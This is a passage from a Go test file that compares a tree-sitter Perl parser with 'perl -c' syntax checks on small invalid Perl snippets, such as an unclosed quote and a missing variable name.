		{"missing var after my", `my = 1;`, false},
		{"unclosed double quote", `my $s = "hello;`, false},
	}

	for _, tc := range snippets {
		t.Run(tc.name, func(t *testing.T) {
			cmd := exec.Command(perlBin, "-c", "-e", tc.code)
			perlErr := cmd.Run()
			perlOK := perlErr == nil

			tree, stop := parse(LangPerl, []byte(tc.code), 0)
			if tree != nil {
				tree.Release()
			}
			astOK := stop == StopNone

			if perlOK != tc.wantValid {
				t.Errorf("perl -c accepted=%v, want %v (err=%v)", perlOK, tc.wantValid, perlErr)
			}
			if astOK != perlOK {
				t.Errorf("differential mismatch for %q: perl -c ok=%v, gotreesitter ok=%v (stop=%q)", tc.code, perlOK, astOK, stop)
			}
		})
	}
}
